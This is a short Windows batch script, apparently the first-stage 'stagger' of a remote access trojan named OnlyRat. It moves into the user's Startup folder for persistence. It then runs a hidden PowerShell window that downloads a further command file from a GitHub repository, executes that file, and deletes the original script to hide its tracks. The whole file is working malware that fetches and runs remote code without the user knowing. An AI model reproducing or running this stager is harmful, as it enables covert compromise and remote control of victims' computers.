@echo off
@REM Initial stagger for OnlyRat
@REM Created by : COSMO
@REM move into startup directory
@REM Get the initial directory
set "INITIALPATH=%cd%"
cd C:/Users/%username%/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup
@REM write payloads to startup

powershell powershell.exe -windowstyle hidden "Invoke-WebRequest -Uri https://github.com/dktemmy/RAT/blob/main/Resources/wget.cmd?raw=true -o wget.cmd";
powershell ./wget.cmd
cd "%INITIALPATH%"
del initial.cmd
